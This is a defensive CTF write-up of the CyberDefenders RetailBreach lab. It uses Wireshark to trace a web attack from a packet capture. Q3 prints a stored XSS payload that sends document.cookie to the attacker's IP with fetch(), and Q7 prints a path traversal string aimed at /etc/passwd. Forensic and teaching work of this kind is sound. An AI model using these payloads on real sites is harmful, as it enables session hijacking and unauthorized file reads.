# RetailBreach — CyberDefenders Writeup

- **Platform:** CyberDefenders
- **Category:** Network Forensics
- **Artifact:** `RetailBreach.pcap`
- **Tool:** Wireshark
- **Status:** Completed
- **Time zone:** UTC unless otherwise stated
- **Lab:** https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/

## Scenario and scope

ShopSphere noticed unusual administrative logins and customer account anomalies. The task is to reconstruct the suspicious web activity from a packet capture: identify the source, inspect the web requests, and explain how the attacker gained access to the administrative session and a sensitive file.

The seven sections below follow the lab questions. **Evidence note:** the PCAP and my own screenshots are not included here. The concrete values below were cross-checked against the public references at the end. Packet numbers and the exact timestamp should be checked against `RetailBreach.pcap` before adding screenshots.

## Q1. What is the attacker's IP address?

### Analysis

Start with **Statistics → Conversations → IPv4** and inspect HTTP traffic from the most active clients. A useful filter for following the suspicious source is:

```wireshark
ip.addr == 111.224.180.128 && http
```

This address is associated with repeated path probes, a malicious review submission, and later administrative requests. The full sequence makes the attribution stronger than traffic volume alone.

### Evidence to add


### Answer

```text
111.224.180.128
```

## Q2. Which tool performed directory brute-forcing?

### Analysis

Filter the attacker's HTTP requests and examine the rapid sequence of requests for different paths:

```wireshark
ip.src == 111.224.180.128 && http.request.method == "GET"
```

Open one of those requests and expand **Hypertext Transfer Protocol → User-Agent**, or use **Follow → HTTP Stream**. The User-Agent identifies `gobuster/3.6`. The varied paths and repeated GETs explain the tool's role; the header identifies its name and version.

### Evidence to add



### Answer

```text
Gobuster
```

## Q3. What XSS payload did the attacker submit?

### Analysis

Look for POST requests from the attacker to the review feature:

```wireshark
ip.src == 111.224.180.128 && http.request.method == "POST" && http.request.uri contains "reviews.php"
```

Inspect the form data in the HTTP request. The script is URL-encoded in transit; decode the form value once to read the JavaScript. The decoded payload is:

```html
<script>fetch('http://111.224.180.128/'+document.cookie);</script>
```

`document.cookie` reads cookies available to page JavaScript. The `fetch()` call places that value in a request to the attacker's address. The payload is submitted through a review and later served to another visitor, consistent with stored XSS. The submission alone does not show that the script executed; the subsequent admin visit and outbound request support that conclusion.

### Evidence to add



### Answer

```text
<script>fetch('http://111.224.180.128/'+document.cookie);</script>
```

## Q4. When did the admin encounter the injected script?

### Analysis

Find visits to the review page from a client other than the attacker:

```wireshark
http.request.method == "GET" && http.request.uri contains "reviews.php" && ip.src != 111.224.180.128
```

Compare each request with the XSS submission. The earlier review visit predates the injection; the later visit from `135.143.142.5` is the relevant one. In Wireshark, set **View → Time Display Format → UTC Date and Time of Day** and use the **request frame's arrival time**, rather than the server's HTTP `Date` response header.

The public packet analysis reports `2024-03-29 12:09:50.869688 UTC` for that later visit. Verify the precision against the local PCAP before submitting an exact-time answer.

### Evidence to add



### Answer

```text
2024-03-29 12:09:50 UTC
```

## Q5. Which session token was stolen and reused?

### Analysis

Inspect the admin's review request and the outbound request caused by the injected JavaScript. The session value appears as `PHPSESSID` in the HTTP traffic. Then look for the same value in requests originating from the attacker:

```wireshark
ip.src == 111.224.180.128 && http.cookie contains "lqkctf24s9h9lg67teu8uevn3q"
```

The same token appearing first in the admin's session and later in requests from `111.224.180.128` is evidence of session reuse. This is more specific than merely finding the value once in the capture.

### Evidence to add



### Answer

```text
lqkctf24s9h9lg67teu8uevn3q
```

## Q6. Which script did the attacker exploit?

### Analysis

After the session reuse, inspect the attacker's requests to the admin area:

```wireshark
ip.src == 111.224.180.128 && http.request.uri contains "log_viewer.php"
```

The request path identifies `log_viewer.php`. Its `file` parameter accepts a filename; the later request supplies traversal sequences to escape the intended log directory. The vulnerable behavior is the server's handling of that parameter, not the script name alone.

### Evidence to add



### Answer

```text
log_viewer.php
```

## Q7. What payload targeted the sensitive system file?

### Analysis

Follow the requests to `log_viewer.php` and inspect the `file` query parameter. The traversal value is:

```text
../../../../../etc/passwd
```

Each `../` moves up one directory level; `/etc/passwd` is the target path. The full request is:

```text
/admin/log_viewer.php?file=../../../../../etc/passwd
```

The request proves an attempt to read a file outside the intended log directory. Confirming that the file contents were returned requires checking the matching HTTP response body.

### Evidence to add



### Answer

```text
../../../../../etc/passwd
```

## Attack sequence

| Order | Observation | Why it matters |
| --- | --- | --- |
| 1 | Automated GET requests with a `gobuster/3.6` User-Agent | Directory and file discovery |
| 2 | POST to `reviews.php` containing a cookie-exfiltration script | Stored XSS injection |
| 3 | Admin visits the review page after injection | Opportunity for the script to run |
| 4 | Admin session value appears in attacker-controlled traffic | Cookie theft |
| 5 | Attacker reuses the admin `PHPSESSID` | Session hijacking |
| 6 | Request to `log_viewer.php` includes `../../../../../etc/passwd` | Path traversal against a local file |

## Conclusion and lessons learned

The case chains several web weaknesses: path enumeration exposed useful routes, an unsafe review field delivered JavaScript to the admin, and the stolen session was reused to reach a file-reading endpoint. The packet-level links between the POST, admin visit, cookie value, and later requests are the key evidence.

For a real incident, I would preserve the PCAP and server logs, invalidate affected sessions, fix output encoding in reviews, and constrain the log viewer to an allowlist of files.

The investigation also shows why request and response evidence should be separated. A suspicious request proves intent; the response and subsequent activity are needed to establish what succeeded.

## References

- [CyberDefenders RetailBreach lab](https://cyberdefenders.org/blueteam-ctf-challenges/retailbreach/)
- [CyberDefenders RetailBreach walkthrough](https://cyberdefenders.org/walkthroughs/retailbreach/)
- [RetailBreach analysis by El OMARI Zakaria](https://zakaria-elomari.github.io/posts/cyberdefenders-retailbreach-network-forensics/) — cross-check for payload, token, and request path
- [RetailBreach analysis by Qusayfarid](https://medium.com/@qusayfarid03/retailbreach-lab-investigating-a-web-application-attack-with-wireshark-52b7b0609dac) — cross-check for the admin visit timestamp
